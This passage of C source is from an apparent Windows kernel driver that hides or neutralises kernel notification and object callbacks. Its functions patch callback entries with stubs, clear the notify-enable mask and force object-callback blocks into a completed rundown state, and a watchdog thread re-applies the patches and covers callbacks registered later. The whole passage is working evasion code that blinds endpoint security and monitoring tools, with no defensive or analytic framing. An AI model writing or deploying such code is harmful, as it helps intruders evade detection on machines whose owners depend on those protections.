        Response->TotalActive != 0) {
        (VOID)KppWatchStart();
    }

    DbgPrint("CtxSvc: hide notify mode=%lu patched=%lu skipped=%lu failed=%lu active=%lu\n",
             mode, Response->Patched, Response->Skipped, Response->Failed, Response->TotalActive);

    /* Per-entry failures are reported in the counters; the call itself worked. */
    return STATUS_SUCCESS;
}

NTSTATUS
KppHideOb(const KPP_HIDE_REQUEST *Request, KPP_HIDE_RESPONSE *Response)
{
    ULONG count;
    ULONG i;
    ULONG mode = KPP_HIDE_MODE_GHOST;
    NTSTATUS status;

    if (Response == NULL) {
        return STATUS_INVALID_PARAMETER;
    }
    RtlZeroMemory(Response, sizeof(*Response));
    if (!g_HideReady) {
        return STATUS_UNSUCCESSFUL;
    }
    status = KppResolveHideMode(Request, &mode);
    if (!NT_SUCCESS(status)) {
        return status;
    }

    ExAcquireFastMutex(&g_PatchLock);

    if (mode == KPP_HIDE_MODE_PHANTOM) {
        count = KppCollectObTargets(g_Targets, KPP_TARGET_MAX);
        if (count == 0) {
            DbgPrint("CtxSvc: hide ob - no targets collected\n");
        }
        {
            ULONG_PTR lastBlock = 0;
            for (i = 0; i < count; i++) {
                if (g_Targets[i].Block == lastBlock) {
                    continue; /* pre and post share one operation block */
                }
                lastBlock = g_Targets[i].Block;
                (VOID)KppPhantomCompleteRundown(lastBlock, g_Targets[i].Slot, Response);
            }
        }
    } else {
        count = KppCollectObTargets(g_Targets, KPP_TARGET_MAX);
        if (count == 0) {
            DbgPrint("CtxSvc: hide ob - no targets collected\n");
        }

        for (i = 0; i < count; i++) {
            if (mode == KPP_HIDE_MODE_GHOST) {
                ULONG64 current = 0;
                ULONG64 function;

                if (!KppSafeReadU64(g_Targets[i].FunctionField, &current) || current == 0) {
                    Response->Failed++;
                    continue;
                }
                function = KppEffectiveFunction(g_Targets[i].FunctionField, current);
                (VOID)KppGhostApplyOne(g_Targets[i].Kind,
                                       g_Targets[i].Table,
                                       g_Targets[i].Slot,
                                       (ULONG_PTR)function,
                                       Response);
            } else {
                volatile ULONG64 *field = (volatile ULONG64 *)g_Targets[i].FunctionField;
                (VOID)KppApplyOne(g_Targets[i].Kind,
                                  g_Targets[i].Table,
                                  g_Targets[i].Slot,
                                  field,
                                  KppReplacementFor(g_Targets[i].Kind, mode),
                                  Response);
            }
        }
    }

    Response->Mode = mode;
    KppCountActive(&Response->TotalActive);
    ExReleaseFastMutex(&g_PatchLock);

    if ((mode == KPP_HIDE_MODE_GHOST || mode == KPP_HIDE_MODE_PHANTOM) &&
        Response->TotalActive != 0) {
        (VOID)KppWatchStart();
    }

    DbgPrint("CtxSvc: hide ob mode=%lu patched=%lu skipped=%lu failed=%lu active=%lu\n",
             mode, Response->Patched, Response->Skipped, Response->Failed, Response->TotalActive);

    return STATUS_SUCCESS;
}

NTSTATUS
KppHideStatus(KPP_PATCH_RESPONSE *Response)
{
    ULONG i;

    if (Response == NULL) {
        return STATUS_INVALID_PARAMETER;
    }
    RtlZeroMemory(Response, sizeof(*Response));
    if (!g_HideReady) {
        return STATUS_UNSUCCESSFUL;
    }

    ExAcquireFastMutex(&g_PatchLock);
    Response->Count = g_PatchCount;
    for (i = 0; i < g_PatchCount && i < KPP_PATCH_MAX; i++) {
        KPP_PATCH_RECORD *rec = &Response->Records[i];
        rec->Field = (ULONGLONG)(ULONG_PTR)g_Patches[i].Field;
        rec->Original = g_Patches[i].Original;
        rec->Replacement = g_Patches[i].Replacement;
        rec->Kind = g_Patches[i].Kind;
        rec->Table = g_Patches[i].Table;
        rec->Slot = g_Patches[i].Slot;
        rec->Active = g_Patches[i].Active ? 1u : 0u;
    }
    ExReleaseFastMutex(&g_PatchLock);
    return STATUS_SUCCESS;
}

/* Caller holds g_PatchLock. */
static BOOLEAN
KppRestoreSlot(ULONG Index)
{
    ULONG64 current = 0;

    if (Index >= g_PatchCount || !g_Patches[Index].Active) {
        return FALSE;
    }
    if (g_Patches[Index].Kind == KPP_PATCH_KIND_MASK_NOTIFY) {
        ULONG_PTR maskAddress = KppGetNotifyMask();
        volatile LONG *mask = (volatile LONG *)maskAddress;

        if (maskAddress == 0 || (ULONG_PTR)g_Patches[Index].Field != maskAddress ||
            (maskAddress & 3u) != 0 || !KppIsKernelAddress(maskAddress) ||
            !KppNtDataContains(maskAddress)) {
            return FALSE;
        }
        /* Re-enable every notify class. Bits for classes with no registered
         * callbacks are harmless; the kernel clears them when their count
         * reaches zero. */
        InterlockedOr(mask, (LONG)KPP_NOTIFY_MASK_BITS);
        if ((InterlockedCompareExchange(mask, 0, 0) & (LONG)KPP_NOTIFY_MASK_BITS) !=
            (LONG)KPP_NOTIFY_MASK_BITS) {
            return FALSE;
        }
        g_Patches[Index].Active = FALSE;
        return TRUE;
    }
    if (g_Patches[Index].Kind == KPP_PATCH_KIND_OB_RUNDOWN) {
        volatile LONG64 *field = (volatile LONG64 *)g_Patches[Index].Field;
        ULONG_PTR block;

        if (!KppValidateFieldAddress((volatile ULONG64 *)field)) {
            return FALSE;
        }
        block = (ULONG_PTR)g_Patches[Index].Field - KPP_OB_ENTRY_RUNDOWN_OFFSET;
        /* Only undo our completed state for a block that is still linked.
         * A block that was unregistered in the meantime was freed by the
         * kernel; touching its old address would corrupt recycled pool. */
        if (KppObBlockIsLive(block)) {
            (VOID)InterlockedCompareExchange64(field, 0, 1);
        }
        g_Patches[Index].Active = FALSE;
        return TRUE;
    }
    if (KppPatchIsEntry(g_Patches[Index].Kind)) {
        ULONG_PTR entry = (ULONG_PTR)g_Patches[Index].Field;
        ULONG patchLen = KppGhostPatchLen(g_Patches[Index].Kind);

        if (!KppCodeHead(entry, &current)) {
            return FALSE;
        }
        /* Only restore when the entry still holds the image we installed. */
        if (current == g_Patches[Index].Replacement) {
            if (!KppCodeCommit(entry, current, g_Patches[Index].Original, patchLen)) {
                return FALSE;
            }
            if (!KppCodeHead(entry, &current) || current != g_Patches[Index].Original) {
                return FALSE;
            }
        }
        g_Patches[Index].Active = FALSE;
        return TRUE;
    }
    if (!KppReadPointerField(g_Patches[Index].Field, &current)) {
        return FALSE;
    }
    /* Only restore when the field still holds the stub we installed. */
    if (current == g_Patches[Index].Replacement) {
        if (!KppWritePointerField(g_Patches[Index].Field, g_Patches[Index].Original)) {
            return FALSE;
        }
        if (!KppReadPointerField(g_Patches[Index].Field, &current) ||
            current != g_Patches[Index].Original) {
            return FALSE;
        }
    }
    g_Patches[Index].Active = FALSE;
    return TRUE;
}

NTSTATUS
KppHideRestoreAll(KPP_HIDE_RESPONSE *Response)
{
    ULONG i;
    ULONG restored = 0;
    ULONG failed = 0;

    if (Response == NULL) {
        return STATUS_INVALID_PARAMETER;
    }
    RtlZeroMemory(Response, sizeof(*Response));
    if (!g_HideReady) {
        return STATUS_UNSUCCESSFUL;
    }
    KppWatchStop();

    ExAcquireFastMutex(&g_PatchLock);
    for (i = 0; i < g_PatchCount; i++) {
        if (!g_Patches[i].Active) {
            continue;
        }
        if (KppRestoreSlot(i)) {
            restored++;
        } else {
            failed++;
        }
    }
    Response->Patched = restored;
    Response->Failed = failed;
    KppCountActive(&Response->TotalActive);
    ExReleaseFastMutex(&g_PatchLock);

    DbgPrint("CtxSvc: restore all restored=%lu failed=%lu active=%lu\n",
             restored, failed, Response->TotalActive);
    return STATUS_SUCCESS;
}

NTSTATUS
KppHideRestoreOne(const KPP_RESTORE_ONE_REQUEST *Request, KPP_HIDE_RESPONSE *Response)
{
    BOOLEAN ok = FALSE;

    if (Request == NULL || Response == NULL) {
        return STATUS_INVALID_PARAMETER;
    }
    RtlZeroMemory(Response, sizeof(*Response));
    if (!g_HideReady) {
        return STATUS_UNSUCCESSFUL;
    }
    if (Request->Index >= g_PatchCount) {
        return STATUS_INVALID_PARAMETER;
    }
    KppWatchStop();

    ExAcquireFastMutex(&g_PatchLock);
    if (g_Patches[Request->Index].Active) {
        ok = KppRestoreSlot(Request->Index);
    } else {
        Response->Skipped = 1;
    }
    if (ok) {
        Response->Patched = 1;
    } else if (Response->Skipped == 0) {
        Response->Failed = 1;
    }
    KppCountActive(&Response->TotalActive);
    ExReleaseFastMutex(&g_PatchLock);
    return STATUS_SUCCESS;
}

VOID
KppHideTeardown(VOID)
{
    ULONG i;
    ULONG failed = 0;

    if (!g_HideReady) {
        return;
    }

    KppWatchStop();

    ExAcquireFastMutex(&g_PatchLock);
    for (i = 0; i < g_PatchCount; i++) {
        if (!g_Patches[i].Active) {
            continue;
        }
        if (!KppRestoreSlot(i)) {
            failed++;
        }
    }
    g_PatchCount = 0;
    g_HideReady = FALSE;
    ExReleaseFastMutex(&g_PatchLock);

    /* Give any in-flight call through a stub a moment to return before the
     * image is unmapped. DriverUnload runs at PASSIVE_LEVEL. */
    {
        LARGE_INTEGER delay;
        delay.QuadPart = -10000; /* relative 1 ms */
        (VOID)KeDelayExecutionThread(KernelMode, FALSE, &delay);
    }

    if (failed != 0) {
        DbgPrint("CtxSvc: WARNING teardown failed to restore %lu patch(es)\n", failed);
    } else {
        DbgPrint("CtxSvc: teardown restored all patches\n");
    }
}

/* ------------------------------------------------------------------------- */
/* Self-heal watchdog                                                         */
/* ------------------------------------------------------------------------- */

/* Caller holds g_PatchLock. Re-arms every live notify / OB callback entry and
 * picks up callbacks registered after the hide call. */
static VOID
KppWatchGhostLocked(VOID)
{
    KPP_HIDE_RESPONSE totals;
    ULONG count;
    ULONG i;

    RtlZeroMemory(&totals, sizeof(totals));

    count = KppCollectNotifyTargets(g_WatchTargets, KPP_TARGET_MAX);
    for (i = 0; i < count; i++) {
        ULONG64 current = 0;
        ULONG64 function;

        if (!KppSafeReadU64(g_WatchTargets[i].FunctionField, &current) || current == 0) {
            continue;
        }
        function = KppEffectiveFunction(g_WatchTargets[i].FunctionField, current);
        (VOID)KppGhostApplyOne(g_WatchTargets[i].Kind,
                               g_WatchTargets[i].Table,
                               g_WatchTargets[i].Slot,
                               (ULONG_PTR)function,
                               &totals);
    }

    count = KppCollectObTargets(g_WatchTargets, KPP_TARGET_MAX);
    for (i = 0; i < count; i++) {
        ULONG64 current = 0;
        ULONG64 function;

        if (!KppSafeReadU64(g_WatchTargets[i].FunctionField, &current) || current == 0) {
            continue;
        }
        function = KppEffectiveFunction(g_WatchTargets[i].FunctionField, current);
        (VOID)KppGhostApplyOne(g_WatchTargets[i].Kind,
                               g_WatchTargets[i].Table,
                               g_WatchTargets[i].Slot,
                               (ULONG_PTR)function,
                               &totals);
    }
}

/* Caller holds g_PatchLock. Re-clears PspNotifyEnableMask whenever a
 * registration worker (or callback blocker) sets a notify class bit again. */
static VOID
KppWatchPhantomMaskLocked(VOID)
{
    ULONG_PTR maskAddress = KppGetNotifyMask();

    if (maskAddress != 0 && (maskAddress & 3u) == 0 &&
        KppIsKernelAddress(maskAddress) && KppNtDataContains(maskAddress)) {
        volatile LONG *mask = (volatile LONG *)maskAddress;
        if (!KppMaskBitsClear(mask)) {
            InterlockedAnd(mask, ~(LONG)KPP_NOTIFY_MASK_BITS);
        }
    }
}

/* Caller holds g_PatchLock. Completes the rundown of every live OB op block,
 * including blocks registered after hide. */
static VOID
KppWatchPhantomObLocked(VOID)
{
    KPP_HIDE_RESPONSE totals;
    ULONG count;
    ULONG i;

    RtlZeroMemory(&totals, sizeof(totals));
    count = KppCollectObTargets(g_WatchTargets, KPP_TARGET_MAX);
    {
        ULONG_PTR lastBlock = 0;
        for (i = 0; i < count; i++) {
            if (g_WatchTargets[i].Block == lastBlock) {
                continue;
            }
            lastBlock = g_WatchTargets[i].Block;
            (VOID)KppPhantomCompleteRundown(lastBlock, g_WatchTargets[i].Slot, &totals);
        }
    }

    /* Retire records whose op block left the object-type list (unregistered
     * and freed by its owner); never touch a stale pool address again. */
    for (i = 0; i < g_PatchCount; i++) {
        ULONG_PTR block;
        ULONG j;
        BOOLEAN live = FALSE;

        if (!g_Patches[i].Active || g_Patches[i].Kind != KPP_PATCH_KIND_OB_RUNDOWN) {
            continue;
        }
        block = (ULONG_PTR)g_Patches[i].Field - KPP_OB_ENTRY_RUNDOWN_OFFSET;
        for (j = 0; j < count; j++) {
            if (g_WatchTargets[j].Block == block) {
                live = TRUE;
                break;
            }
        }
        if (!live) {
            g_Patches[i].Active = FALSE;
        }
    }
}

static VOID
KppWatchTick(VOID)
{
    BOOLEAN anyEntry = FALSE;
    BOOLEAN anyMask = FALSE;
    BOOLEAN anyRundown = FALSE;
    ULONG i;

    ExAcquireFastMutex(&g_PatchLock);
    for (i = 0; i < g_PatchCount; i++) {
        if (!g_Patches[i].Active) {
            continue;
        }
        if (KppPatchIsEntry(g_Patches[i].Kind)) {
            anyEntry = TRUE;
        } else if (g_Patches[i].Kind == KPP_PATCH_KIND_MASK_NOTIFY) {
            anyMask = TRUE;
        } else if (g_Patches[i].Kind == KPP_PATCH_KIND_OB_RUNDOWN) {
            anyRundown = TRUE;
        }
    }
    if (anyEntry) {
        KppWatchGhostLocked();
    }
    if (anyMask) {
        KppWatchPhantomMaskLocked();
    }
    if (anyRundown) {
        KppWatchPhantomObLocked();
    }
    ExReleaseFastMutex(&g_PatchLock);
    InterlockedIncrement(&g_WatchRuns);
}

static VOID
KppWatchThread(PVOID Context)
{
    LARGE_INTEGER interval;

    UNREFERENCED_PARAMETER(Context);
    KeSetEvent(&g_WatchStart, IO_NO_INCREMENT, FALSE);
    interval.QuadPart = -10000LL * KPP_WATCH_INTERVAL_MS;

    for (;;) {
        NTSTATUS status = KeWaitForSingleObject(&g_WatchStop, Executive, KernelMode,
                                                FALSE, &interval);
        if (status != STATUS_TIMEOUT || g_WatchStopFlag != 0) {
            break;
        }
        KppWatchTick();
    }
    PsTerminateSystemThread(STATUS_SUCCESS);
}

static NTSTATUS
KppWatchStart(VOID)
{
    HANDLE threadHandle = NULL;
    NTSTATUS status;

    KeWaitForSingleObject(&g_WatchMutex, Executive, KernelMode, FALSE, NULL);
    if (g_WatchThread != NULL) {
        KeReleaseMutex(&g_WatchMutex, FALSE);
        return STATUS_SUCCESS;
    }

    KeClearEvent(&g_WatchStop);
    KeInitializeEvent(&g_WatchStart, NotificationEvent, FALSE);
    InterlockedExchange(&g_WatchStopFlag, 0);

    status = PsCreateSystemThread(&threadHandle, THREAD_ALL_ACCESS, NULL, NULL, NULL,
                                  KppWatchThread, NULL);
    if (!NT_SUCCESS(status)) {
        KeReleaseMutex(&g_WatchMutex, FALSE);
        return status;
    }
    status = ObReferenceObjectByHandle(threadHandle, THREAD_ALL_ACCESS, *PsThreadType,
                                       KernelMode, (PVOID *)&g_WatchThread, NULL);
    (VOID)ZwClose(threadHandle);
    if (!NT_SUCCESS(status)) {
        g_WatchThread = NULL;
        KeReleaseMutex(&g_WatchMutex, FALSE);
        return status;
    }
    KeReleaseMutex(&g_WatchMutex, FALSE);

    KeWaitForSingleObject(&g_WatchStart, Executive, KernelMode, FALSE, NULL);
    return STATUS_SUCCESS;
}

static VOID
KppWatchStop(VOID)
{
    PETHREAD thread;

    KeWaitForSingleObject(&g_WatchMutex, Executive, KernelMode, FALSE, NULL);
    thread = g_WatchThread;
    g_WatchThread = NULL;
    if (thread != NULL) {
        InterlockedExchange(&g_WatchStopFlag, 1);
        KeSetEvent(&g_WatchStop, IO_NO_INCREMENT, FALSE);
    }
    KeReleaseMutex(&g_WatchMutex, FALSE);

    if (thread != NULL) {
        KeWaitForSingleObject(thread, Executive, KernelMode, FALSE, NULL);
        ObDereferenceObject(thread);
    }
}

VOID
KppHideFillRuntimeStatus(KPP_RUNTIME_RESPONSE *Response)
{
    ULONG i;
    ULONG maskActive = 0;
    ULONG_PTR maskAddress;
    ULONG maskValue = 0;

    if (Response == NULL) {
        return;
    }
    maskAddress = KppGetNotifyMask();
    if (maskAddress != 0 && (maskAddress & 3u) == 0 &&
        KppIsKernelAddress(maskAddress) && KppNtDataContains(maskAddress)) {
        maskValue = (ULONG)InterlockedCompareExchange((volatile LONG *)maskAddress, 0, 0);
        Response->Flags |= KPP_RUNTIME_FLAG_MASK_RESOLVED;
    }

    ExAcquireFastMutex(&g_PatchLock);
    for (i = 0; i < g_PatchCount; i++) {
        if (g_Patches[i].Active && g_Patches[i].Kind == KPP_PATCH_KIND_MASK_NOTIFY) {
            maskActive = 1;
            break;
        }
    }
    ExReleaseFastMutex(&g_PatchLock);

    KeWaitForSingleObject(&g_WatchMutex, Executive, KernelMode, FALSE, NULL);
    if (g_WatchThread != NULL) {
        Response->Flags |= KPP_RUNTIME_FLAG_WATCHDOG;
    }
    KeReleaseMutex(&g_WatchMutex, FALSE);

    Response->NotifyMaskPatched = maskActive;
    Response->WatchdogRuns = (ULONG)InterlockedCompareExchange(&g_WatchRuns, 0, 0);
    Response->NotifyMask = (ULONGLONG)maskAddress;
    Response->NotifyMaskValue = maskValue;
}
